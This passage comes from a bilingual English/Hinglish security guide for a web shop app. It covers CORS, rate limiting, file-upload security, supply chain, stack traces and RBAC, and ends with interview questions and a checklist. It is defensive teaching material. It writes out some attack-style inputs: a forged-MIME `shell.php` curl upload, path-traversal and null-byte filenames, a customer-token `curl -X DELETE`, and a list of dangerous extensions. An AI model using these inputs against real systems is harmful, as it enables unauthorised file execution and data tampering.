guesses na chala paaye. Credential-stuffing bot ek minute mein 10,000 pairs khushi-khushi try kar
lega. **Rate limiting hi "har guess mehnga" ko "kul milakar namumkin" mein badalta hai.**

**Aur yeh apni suraksha bhi hai.** bcrypt cost 12 **har attempt par** ~250ms CPU jalata hai. Bina
throttle wala `/login` isliye khud aapke server par **CPU-exhaustion DoS** hai: attacker ko botnet
nahi, sirf ek loop chahiye.

**Is project mein.** `rateLimit.ts:25` (`authLimiter`, 20/15min, `skipSuccessfulRequests: true` —
warna ek NAT ke peeche baitha bhara hua office sirf kaam karke khud ko lock kar lega), `:44`
(`apiLimiter`, 300/min). `app.ts:111-112` — routers se **pehle** mount, taaki flood database aur
bcrypt tak pahunche hi na.

**Jo cheez logon ko pakadti hai:** `app.set('trust proxy', 1)` (`app.ts:46`). Reverse proxy ke peeche
socket ka remote address *proxy ka* hota hai, to iske bina limiter poore internet ko **ek IP** samajh
lega. Par `1` par dhyaan do: sirf ek hop trust karo. **Saare** proxies trust karne se client
`X-Forwarded-For` spoof karke limiter se bach nikalega — aisa "fix" jo bug se bura hai.

#### CORS — asal mein hai kya

**CORS ek BROWSER ki paabandi hai, server ki nahi. Jawab isi line se shuru karo.**

Same-Origin Policy woh niyam hai jo **browser apne chalte hue JavaScript par** lagata hai: origin A ka
script origin B ka response **padh** nahi sakta. CORS woh tareeka hai jisse origin B kehta hai "theek
hai, A mera response padh sakta hai."

Teen baatein jo log galat samajhte hain:

1. **CORS aapke server ko protect nahi karta.** `curl` ke paas same-origin policy hai hi nahi. Postman
   ke paas nahi. Python script ke paas nahi. **CORS sirf browsers ko rokta hai.** Agar aapki API sirf
   CORS se "protected" hai, to woh protected hai hi nahi.
2. **CORS CSRF se nahi bachata.** Forged request **jaati hai**, cookies **lagti hain**. CORS sirf yeh
   tay karta hai ki attacker ka JS **response padh sakta hai ya nahi** — aur jo CSRF order place kar
   deta hai, usko response se matlab hi nahi.
3. **Preflight hamesha nahi jaata.** "Simple" requests (GET, ya
   `application/x-www-form-urlencoded`/`multipart/form-data`/`text/plain` wali POST bina custom headers
   ke) seedhi chali jaati hain, **bina `OPTIONS` ke**. Isiliye HTML `<form>` aapko CSRF kar sakta hai
   aur `Content-Type: application/json` wala `fetch()` nahi.

**`Access-Control-Allow-Origin: *` ke saath credentials spec mein MANA hai.** Discourage nahi — mana;
browser response hi thukra dega. Wajah wahi design ka sabak hai: wildcard + credentials ka matlab hota
ki **internet ki har website** aapke users ki cookies se aapki API par authenticated request karke
jawab padh sakti. Spec khatarnaak config ko *namumkin* bana deti hai, sirf "mat karo" nahi kehti.

**Is project mein.** `app.ts:67-72` (`origin: env.CLIENT_ORIGIN`, `credentials: true`) aur dev mein
`vite.config.ts:20-28` ka proxy, jisse browser **same-origin** dekhta hai.

---

### Interview questions — §13

**Basic — "What is CORS?"**
> A browser mechanism. The same-origin policy stops JS on one origin from reading responses from another; CORS headers are how the target origin opts in. It is enforced by the browser, not the server.

**Intermediate — "Why can't I use `Access-Control-Allow-Origin: *` with `credentials: true`?"**
> The spec forbids it, and the browser will reject the response. If it were allowed, any website on the internet could make authenticated requests to your API using your users' ambient cookies and read the results. `credentials: true` therefore requires an explicit origin — which is why `app.ts:69` reads it from the environment per deployment.

**Advanced — "We turned on permissive CORS to fix a bug. Are we now vulnerable?"**
> It depends on what "permissive" means, and this is where the details matter. `origin: '*'` **without** credentials exposes only what an unauthenticated attacker could already fetch with `curl` — usually not a vulnerability, just noise. But `origin: (req) => req.headers.origin` with `credentials: true` — i.e. reflecting whatever origin asked — is catastrophic: it is a wildcard that *passes* the spec's check, and now `evil.tld`'s JavaScript can make authenticated cross-origin requests as any logged-in visitor and **read the responses**. That is a full account-data exfiltration primitive, and it is a genuinely common "we just wanted to unblock the frontend team" mistake. Also worth saying: CORS was never the thing protecting the endpoint. Authentication and authorization were. If loosening CORS makes you *vulnerable*, the endpoint was already relying on the browser to enforce something the server should have.

---

## 14. File-upload security

### 🇬🇧 English

**The threats, in order of severity:**

1. **Remote code execution.** An attacker uploads `shell.php` and your web server executes it because
   the upload directory is inside a path the server will run. Game over.
2. **Stored XSS.** An uploaded file that is really HTML (or an **SVG**, which is an XML document that
   can carry `<script>`) is served from **your origin**, so it runs in your security context and can
   read your tokens.
3. **Path traversal.** The client's filename is `../../src/config/env.ts`. Write it to disk as-is and
   you overwrite application source.
4. **Denial of service.** A 4GB upload, or 10,000 multipart fields, or filling the disk.
5. **Overwrite / collision.** Two users upload `photo.jpg`; the second silently destroys the first's
   image, and now user A's product shows user B's photo.

**The rules:**

**Never use `file.originalname` as the filename.** It is attacker-controlled text. `path.basename`
blunts traversal, but it is a patch on a design flaw — and it does not help with collisions or with
null-byte tricks (`shell.php%00.jpg`). **The fix is to not have the problem:** use the client's name
for exactly one thing (reading its extension, which you then validate) and give the file on disk **a
name you generated**. 16 random bytes is unguessable, so an attacker also cannot enumerate other
people's uploads.

**`file.mimetype` is a hint, not a fact.** It is **not detected by the server** — it is copied verbatim
out of the `Content-Type` header of the multipart part, **which the client wrote**.
`curl -F "file=@shell.php;type=image/png"` sends a PHP script that claims to be a PNG, and multer will
faithfully report `image/png`.

**So: validate the type AND the extension, and require them to agree.** Two independently-supplied
signals means a single forged header no longer gets you in. **This is still only defence in depth, not
proof** — neither says anything about the actual bytes.

**The real guarantees, in order of importance:**

1. **Serve uploads from a separate origin** (or a CDN bucket) with `Content-Disposition: attachment`
   and a hard-coded `Content-Type`, so **even a file that IS a script cannot execute in your origin's
   security context.** This is the one that actually matters. At minimum, serve with
   `X-Content-Type-Options: nosniff` so the browser cannot MIME-sniff the *contents* and decide to
   execute something you called an image.
2. **Sniff the magic bytes** — or better, **re-encode the image through `sharp`** and discard anything
   that does not decode as the image it claims to be. Re-encoding also strips **EXIF**, which routinely
   carries the photographer's **GPS coordinates**.
3. **Never place the upload directory inside a path the server will execute.**
4. **Limits**, enforced *as the stream is consumed*, so an oversized upload is aborted mid-flight rather
   than after you have already written 2GB to disk.

**Use an ALLOW-list, never a block-list.** A block-list of "dangerous" extensions is a game you lose:
`.php5`, `.phtml`, `.svgz`, `.jsp`, `.cshtml`, whatever the next runtime invents. **Enumerate what you
accept; reject everything else by default.**

**And the ordering that is security-critical:** `authenticate` and `authorize` must run **before**
multer. If the upload middleware came first, an anonymous caller could stream a 2MB file to your disk
and only *then* be told 401 — the bytes are already written, and an unauthenticated attacker has a free
way to fill the volume.

**This project.**
- `server/src/middleware/upload.ts:27` — the `ALLOWED` map: an **allow-list** of `image/jpeg` → `['.jpg','.jpeg']`, png, webp, avif. **SVG is deliberately absent** even though it is an image — see §6.
- `upload.ts:59-63` — `filename`: reads the extension from the client's name, then writes `${Date.now()}-${randomBytes(16).toString('hex')}${ext}`. The 45-line comment above it is this section.
- `upload.ts:90-100` — `fileFilter`: requires the declared mimetype **and** the extension to agree, and says plainly why that is not proof.
- `upload.ts:102-114` — `limits`: `fileSize` (413 on exceed), `files: 1`, `fields: 5` ("stops a 10,000-field multipart bomb from exhausting memory").
- `server/src/modules/uploads/upload.routes.ts:19-25` — `authenticate, authorize('admin'), uploadImage, controller` **in that order**, with the comment explaining why.
- `server/src/app.ts:89-99` — `/uploads` served with `X-Content-Type-Options: nosniff` and `Content-Disposition: inline`, `fallthrough: false`.
- `server/src/modules/uploads/upload.controller.ts:15` — returns a **relative** URL (`/uploads/xyz.jpg`), not an absolute one: "baking `http://localhost:4000` into the database means every stored row breaks the day the API moves to a real domain."
- **Client side:** `src/features/admin/components/ImageUpload.tsx:37` (`validateFile`) — and the comment above it is unambiguous: *"These checks are a UX FEATURE, NOT A SECURITY CONTROL. An attacker does not use our form: they `curl -F image=@shell.php` straight at the endpoint, or they open devtools and delete this function. The `accept` attribute is a filter in a file picker, nothing more. What these checks buy us is real, just not security: the user learns in 5ms — instead of after a 30-second upload on hotel wifi — that their 40MB TIFF is not going to work."*

### 🇮🇳 हिंदी

**Khatre, gambheerta ke kram mein:** (1) **Remote code execution** — attacker `shell.php` upload karta
hai aur aapka server usko chala deta hai; (2) **Stored XSS** — upload ki gayi file asal mein HTML ya
**SVG** (XML document jo `<script>` le ja sakta hai) hai aur **aapke origin** se serve hoti hai;
(3) **Path traversal** — client ka filename `../../src/config/env.ts` hai; (4) **DoS** — 4GB upload ya
10,000 fields; (5) **Overwrite** — do users `photo.jpg` bhejte hain.

**Niyam:**

**`file.originalname` ko filename kabhi mat banao.** Woh attacker ka likha text hai. `path.basename`
traversal ko kund kar deta hai, par woh design ki galti par lagaya gaya patch hai. **Fix yeh hai ki
problem ho hi nahi:** client ke naam ka sirf ek istemaal karo (extension padhna, jise aap validate
karoge) aur disk par file ko **apna banaya hua naam** do. 16 random bytes anuman se bahar hain, to
attacker doosron ke uploads enumerate bhi nahi kar sakta.

**`file.mimetype` ek ishaara hai, tathya nahi.** Woh server **detect nahi karta** — woh multipart part
ke `Content-Type` header se hoo-ba-hoo copy hota hai, **jo client ne likha tha**.
`curl -F "file=@shell.php;type=image/png"` PHP script bhejta hai jo khud ko PNG bataati hai, aur multer
imaandari se `image/png` hi report karega.

**Isliye: type AUR extension dono validate karo aur dono ka mel maango.** Do alag-alag signals ka matlab
hai ki ek forged header se kaam nahi banega. **Phir bhi yeh sirf defence in depth hai, sabooot nahi** —
dono mein se koi bhi asli bytes ke baare mein kuch nahi kehta.

**Asli guarantee, kram mein:** (1) uploads ko **alag origin** se serve karo (ya CDN bucket),
`Content-Disposition: attachment` aur fix `Content-Type` ke saath, taaki **jo file sach mein script hai
woh bhi aapke origin ke security context mein chal na sake**; kam se kam
`X-Content-Type-Options: nosniff`. (2) **Magic bytes sniff karo** — ya behtar, image ko `sharp` se
**re-encode** karo (isse EXIF bhi hat jaata hai, jisme aksar photographer ke **GPS coordinates** hote
hain). (3) Upload directory ko kabhi executable path ke andar mat rakho. (4) **Limits**, stream padhte
waqt hi.

**ALLOW-list use karo, block-list kabhi nahi.** "Khatarnaak" extensions ki block-list wala khel aap
haaroge: `.php5`, `.phtml`, `.svgz`, `.jsp`… **Jo accept karna hai woh ginao; baaki sab default mein
reject.**

**Aur woh order jo security-critical hai:** `authenticate` aur `authorize` multer se **pehle** chalne
chahiye. Warna anonymous caller 2MB file disk par likhwa dega aur *phir* usko 401 milega — bytes to
likh chuke.

**Is project mein.** `upload.ts:27` (allow-list, SVG jaan-boojhkar bahar), `:59-63` (apna generated
filename), `:90-100` (mimetype + extension dono), `:102-114` (limits),
`upload.routes.ts:19-25` (guards pehle), `app.ts:89-99` (`nosniff`),
`src/features/admin/components/ImageUpload.tsx:37` (client checks **UX hain, security nahi**).

---

### Interview questions — §14

**Basic — "How do you validate an uploaded image?"**
> Allow-list the content types, check the extension agrees with the declared MIME type, cap the size as the stream is consumed, and generate your own filename. And re-validate everything server-side — the client's checks are UX.

**Intermediate — "Why isn't checking `file.mimetype` enough?"**
> Because the server does not detect it — it copies it out of the `Content-Type` header the client wrote. `curl -F "f=@shell.php;type=image/png"` reports `image/png`. Requiring the extension to agree raises the bar; sniffing the magic bytes or re-encoding the image is what actually verifies the content.

**Advanced — "An attacker uploads a valid PNG that also contains a PHP payload in its metadata (a polyglot). What saves you?"**
> Not the MIME check, not the extension check, not the magic-byte sniff — the file genuinely *is* a PNG. Three things save you, and only these: (1) the uploads directory is not in a path the server will execute; (2) the file is served with a hard-coded `Content-Type` and `X-Content-Type-Options: nosniff`, from a separate origin ideally, so even if it *were* interpreted it cannot execute in your origin's security context (`app.ts:89`); (3) you re-encode the image through `sharp`, which discards everything that is not pixels — and strips the EXIF GPS data while it is there. Content validation is a filter; **execution context is the actual boundary.** That is the answer.

---

## 15. Dependencies, supply chain, and stack traces in production

### 🇬🇧 English

#### Supply chain

Your app has ~20 direct dependencies and **~900 transitive** ones. Each is code you did not write,
running with **your** privileges, in **your** users' browsers. `event-stream`, `ua-parser-js`,
`node-ipc`, `xz-utils` — these are not hypotheticals; they are real, successful supply-chain attacks
that shipped to production in packages people trusted.

This is exactly why §3's argument lands: *"one XSS anywhere — including in a transitive dependency"*
is not paranoia. A compromised npm package **is** JavaScript on your origin, with full access to
`localStorage`, to your DOM, and to your in-memory variables.

**What you actually do about it:**
- `npm audit` in CI, and treat a critical as a build failure, not a notification.
- **Lockfiles committed** (`package-lock.json` is in this repo) — so the build is reproducible and a
  compromised version cannot be silently pulled in by a caret range.
- `npm ci` in CI, never `npm install` (which can update the lockfile).
- Dependabot/Renovate, and actually merge the PRs.
- **Fewer dependencies.** The `left-pad`/`is-odd` reflex is a security liability. Every package you do
  not add is an attack surface you do not have.
- Pin and review anything with a `postinstall` script.
- A **CSP with `connect-src`** so that even a compromised package cannot exfiltrate what it reads.

#### Stack traces must never reach a production client

**Why.** A stack trace hands an attacker a **free map of your system**:
- **absolute filesystem paths** (your username, your deploy layout, your directory structure),
- the **framework and library versions** in play — i.e. exactly which CVEs to try,
- internal module names and your architecture,
- and often **fragments of the failing SQL, or of the values being processed** — which can include the
  very data you were trying to protect.

Information disclosure is its own OWASP category **precisely because it is the reconnaissance step that
makes the *next* exploit cheap.** An attacker who knows you are on `express@4.17.1` with `mysql2` and a
`/home/deploy/app/server/src/modules/orders/` layout has stopped guessing.

**In development it is the fastest debugging tool there is.** So you gate it on the environment, you do
not delete it.

**This project — both ends of the wire:**
- `server/src/middleware/errorHandler.ts:141` — `if (!env.isProduction && error instanceof Error) body.error.stack = error.stack;` The comment at `:133-140` is the paragraph above.
- `server/src/middleware/errorHandler.ts:127` — the **full** error is logged server-side (`console.error`), where the stack belongs. You lose nothing by hiding it from the client.
- `server/src/middleware/errorHandler.ts:78` — a **single** error handler means there is exactly one place that decides what crosses the wire. A per-route `catch` that returns `err.message` would leak from whichever route someone forgot.
- `src/components/common/RouteErrorBoundary.tsx:49` — the client does the same: `{import.meta.env.DEV && ...}` around the `<pre>` that renders the stack.
- `server/src/middleware/authenticate.ts:75-78` — the same discipline applied to *auth* errors: the client is told the token is invalid, but **not why**. "Bad signature" vs "malformed" vs "wrong issuer" is an **oracle an attacker can grind against.**
- `server/src/app.ts:48` — `app.disable('x-powered-by')`. Do not advertise the framework.

### 🇮🇳 हिंदी

#### Supply chain

Aapke app mein ~20 direct dependencies hain aur **~900 transitive**. Har ek woh code hai jo aapne likha
hi nahi, jo **aapke** privileges ke saath, **aapke** users ke browser mein chal raha hai.
`event-stream`, `ua-parser-js`, `node-ipc`, `xz-utils` — yeh kaalpanik nahi hain; yeh asli, safal
supply-chain attacks hain jo production tak pahunche.

Isi wajah se §3 ki dalil sach hai: *"kahin bhi ek XSS — transitive dependency mein bhi"* paranoia nahi
hai. Compromise ho chuka npm package **hai hi** aapke origin par chalta JavaScript, jiske paas
`localStorage`, aapka DOM, aur aapke in-memory variables — sab kuch hai.

**Karna kya hai:** CI mein `npm audit` (critical = build fail, notification nahi), **lockfile commit**
karo, CI mein `npm ci` (kabhi `npm install` nahi), Dependabot/Renovate ke PRs sach mein merge karo,
**kam dependencies** rakho (har package jo aapne nahi jodha, woh attack surface jo aapke paas nahi
hai), `postinstall` script wale packages pin aur review karo, aur **`connect-src` wali CSP** rakho taaki
compromised package jo padhe usko bahar bhej na sake.

#### Stack trace kabhi production client tak nahi jaana chahiye

Stack trace attacker ko **aapke system ka muft naksha** de deta hai: **absolute filesystem paths**
(aapka username, deploy layout), **framework aur library versions** (yaani kaunse CVE try karne hain),
internal module names, aur aksar **fail hui SQL ke tukde ya process ho rahi values** — wahi data jise
aap bachana chahte the.

Information disclosure apni alag OWASP category isliye hai kyunki **yahi woh reconnaissance step hai jo
*agle* exploit ko sasta bana deta hai.** Development mein yeh sabse tez debugging tool hai — isliye usko
environment par gate karo, delete mat karo.

**Is project mein — taar ke dono sire:** `errorHandler.ts:141` (`!env.isProduction` par hi stack),
`:127` (poora error server par log), `:78` (**ek hi** error handler — ek hi jagah tay karti hai ki taar
par kya jaayega), `src/components/common/RouteErrorBoundary.tsx:49` (client par bhi wahi),
`authenticate.ts:75-78` (client ko batao token invalid hai, **kyun nahi** — "bad signature" vs
"malformed" ek **oracle** hai), `app.ts:48` (`x-powered-by` band).

---

### Interview questions — §15

**Basic — "Why not send the stack trace to the client?"**
> It leaks file paths, library versions, internal structure and sometimes data. That is reconnaissance for the next attack. Log it server-side; send the client a code and a message.

**Intermediate — "How do you manage dependency risk?"**
> Committed lockfile, `npm ci` in CI, `npm audit` as a build gate, automated update PRs that you actually merge, and — most effective and least practised — fewer dependencies. Plus a CSP with a tight `connect-src` so a compromised package cannot phone home.

**Advanced — "Your login returns 'Invalid authentication token' for a bad signature and 'Malformed token' for a truncated one. Is that a problem?"**
> Yes — you have built an oracle. An attacker forging tokens now gets a per-attempt signal about *why* they failed, which turns blind guessing into a guided search. The same principle as the login enumeration in §11 and the 404-vs-403 choice in §9: **error messages are an information channel, and an attacker reads them as one.** Collapse them into one opaque failure for the client, and put the detail in the server log where you can actually use it (`authenticate.ts:75`).

---

## 16. RBAC and route guards as implemented here

### 🇬🇧 English

**Role-Based Access Control** in this app is deliberately simple: `role` is `'customer' | 'admin'`, it
is a column on `users`, it is a claim in the access token, and it is checked by one middleware.

**The full chain, from database to button:**

1. **Database.** `users.role` — the source of truth.
2. **Token.** `signAccessToken(user.id, user.role)` puts it in the JWT payload
   (`auth.tokens.ts:21`). It is *signed*, so the client cannot change `customer` → `admin` without the
   secret. It is *readable*, so never put anything secret next to it.
3. **Verification.** `authenticate` verifies the signature and sets `req.user = { id, role }`
   (`authenticate.ts:64`). Note the role comes from a **signature-verified token** — never from a
   header, a query param, or the request body, any of which the caller writes.
4. **Enforcement.** `authorize('admin')` (`authorize.ts:30`) checks `req.user.role` and 403s.
5. **UX.** `<ProtectedRoute requireAdmin>` (`src/components/common/ProtectedRoute.tsx:18`) hides the
   admin routes, and the header hides the admin links.

**Steps 1–4 are the security. Step 5 is the user experience.** They are different things, and the code
says so out loud:

> *"Hiding a button is user experience. It stops honest users from wandering into a screen that will
> only frustrate them. It is not security, because the button was never what called the API — the
> browser was, and the browser is entirely under the caller's control. Anyone can open devtools, read
> the bundle (your admin routes are* in *it), and:*
>
> ```
> curl -X DELETE https://api.shopsphere.dev/api/products/42 \
>      -H "Authorization: Bearer <their own perfectly valid customer token>"
> ```
>
> *There is no browser in that request, so there is no UI check to satisfy."*
> — `server/src/middleware/authorize.ts:8-22`

**The rule of thumb, and it is the sentence to memorise:**

> **Every client-side check is a *duplicate* of a server-side check. If it exists only on the client,
> it does not exist.**

**A staleness subtlety worth raising unprompted.** The role is baked into a token that lives for 15
minutes. **Demote an admin and they stay an admin for up to 15 minutes.** That is inherent to stateless
tokens (§2). Mitigations, in order of cost: accept it (15 minutes is usually fine); shorten the access
token TTL; check the role against the database on genuinely destructive operations; or revoke the
refresh-token family on a role change so the next refresh forces a re-login. This project's `me`
endpoint (`auth.controller.ts:58`) already re-reads the user from the database rather than
reconstructing them from the claims, precisely because "the token proves who you are; it is not a cache
of your record" — which is the same instinct applied to the profile.

**When RBAC is not enough.** RBAC answers "may an *admin* delete products?" It does not answer "may
*this* admin delete *this* product?" — that is **ABAC** (attribute-based) or **ReBAC** (relationship-
based, e.g. Google Zanzibar). The moment you have "a seller may edit their own products, and a regional
manager may edit products in their region", roles alone stop working and you need **object-level**
checks — which is §9 again, and it is why the ownership filter lives *in the query*.

### 🇮🇳 हिंदी

**Role-Based Access Control** yahan jaan-boojhkar simple hai: `role` = `'customer' | 'admin'`, `users`
table ka column, access token ka claim, aur ek middleware usko check karta hai.

**Poori chain, database se button tak:** (1) `users.role` — sach ka srot; (2)
`signAccessToken(user.id, user.role)` usko JWT payload mein daalta hai (`auth.tokens.ts:21`) — *signed*,
to client `customer` ko `admin` nahi bana sakta; (3) `authenticate` signature verify karke
`req.user = { id, role }` set karta hai (`authenticate.ts:64`) — role **signature-verified token** se
aata hai, kisi header/query/body se nahi; (4) `authorize('admin')` (`authorize.ts:30`) 403 deta hai;
(5) `<ProtectedRoute requireAdmin>` admin routes chhupata hai.

**Steps 1–4 security hain. Step 5 user experience hai.** Yeh alag cheezein hain, aur code yeh zor se
kehta hai (`authorize.ts:8-22`): *"Button chhupana user experience hai… kyunki API ko button ne kabhi
call kiya hi nahi — browser ne kiya, aur browser poori tarah caller ke haath mein hai."* Koi bhi
devtools kholkar, bundle padhkar, apne bilkul valid **customer** token se `curl -X DELETE` maar sakta
hai. Us request mein browser hai hi nahi, to satisfy karne ko koi UI check hai hi nahi.

**Yaad rakhne wali line:**

> **Har client-side check ek server-side check ki *nakal* hai. Jo sirf client par hai, woh hai hi
> nahi.**

**Ek staleness ki baareek baat.** Role 15 minute wale token mein pak chuka hai. **Admin ko demote kar do
— woh 15 minute tak admin hi rahega.** Yeh stateless tokens ka swabhav hai (§2). Ilaaj: sweekar kar lo;
ya TTL chhota karo; ya sach mein khatarnaak operations par role DB se check karo; ya role badalne par
refresh-token family revoke kar do.

**RBAC kab kaafi nahi.** RBAC "kya *admin* product delete kar sakta hai?" ka jawab deta hai. "Kya *yeh*
admin *is* product ko delete kar sakta hai?" ka nahi — woh **ABAC/ReBAC** hai. Jaise hi "seller sirf
apne products edit kare, regional manager apne region ke" aata hai, sirf roles se kaam nahi chalta aur
**object-level** checks chahiye — yaani phir se §9, aur isiliye ownership filter *query ke andar* hai.

---

## 17. The security checklist

Use this as the pre-ship review. Every line maps to a section above.

**Auth**
- [ ] Access token in **memory**, never `localStorage` — `src/lib/apiClient.ts:68`
- [ ] Refresh token in an **httpOnly + SameSite + Secure** cookie — `auth.tokens.ts:137`
- [ ] Refresh tokens **rotate**, and **reuse revokes the family** — `auth.service.ts:224`
- [ ] Refresh tokens stored **hashed** (HMAC), never in plaintext — `auth.tokens.ts:68`
- [ ] **Single-flight** refresh queue on the client — `apiClient.ts:111`
- [ ] `TOKEN_EXPIRED` and `UNAUTHENTICATED` are **distinct codes** — `authenticate.ts:67`
- [ ] Logout **revokes server-side**, not just clears the cookie — `auth.service.ts:291`
- [ ] Token secrets are long, random, and **not in the repo** — `server/src/config/env.ts`

**Passwords**
- [ ] bcrypt (or argon2id) with a **tuned cost factor** — `auth.service.ts:46`
- [ ] Login **does not reveal whether an email exists** — same message, same status, **same timing** — `auth.service.ts:156`
- [ ] Password capped at **72 bytes** (bcrypt truncation) — `authSchema.ts:46`
- [ ] The strength meter is labelled as a **nudge, not a control** — `authSchema.ts:113`

**Authorization**
- [ ] `authenticate` **before** `authorize`, always — `product.routes.ts:43`
- [ ] Ownership checks live **in the SQL** — `order.service.ts:330`
- [ ] **404, not 403**, for objects that are not yours — `order.service.ts:312`
- [ ] The owner id comes from the **token**, never the body — `order.controller.ts:12`
- [ ] Client-side guards are treated as **UX only** — `ProtectedRoute.tsx:10`

**Input**
- [ ] Every query **parameterised** — `product.service.ts:16`
- [ ] Dynamic identifiers (ORDER BY) go through a **whitelist** — `product.schema.ts:25`
- [ ] Every endpoint has a **zod schema** on body/query/params — `validate.ts:25`
- [ ] The update `SET` clause comes from a **hard-coded column map** (mass assignment) — `product.service.ts` (`UPDATABLE_COLUMNS`)
- [ ] **No prices, totals or user ids** accepted from the client — `order.schema.ts:23`

**Output**
- [ ] **No `dangerouslySetInnerHTML`** without DOMPurify (this repo has none at all)
- [ ] `href`/`src` from user input is **scheme-validated**
- [ ] **No stack traces in production** — `errorHandler.ts:141`, `RouteErrorBoundary.tsx:49`
- [ ] Error messages do not act as an **oracle** — `authenticate.ts:75`

**Infrastructure**
- [ ] `helmet()` — `app.ts:51`
- [ ] CORS with an **explicit origin** (never `*` with credentials) — `app.ts:67`
- [ ] `trust proxy` set to the **exact hop count** — `app.ts:46`
- [ ] **Rate limiting**, strict on auth, mounted **before** the expensive work — `app.ts:111`
- [ ] Body size limits — `app.ts:76`
- [ ] Uploads: **allow-list**, generated filenames, size caps, `nosniff`, guards **before** multer — `upload.ts`, `upload.routes.ts:19`
- [ ] `npm audit` is a **CI gate**; lockfile committed

---

## Related docs

- **doc 07 — Routing**: the client-side guards, and why they are UX.
- **doc 09 — Forms & API**: the axios interceptor and the shared zod schemas in full.
- **doc 10 — Testing & a11y**: how you would test the auth flow without a live server.
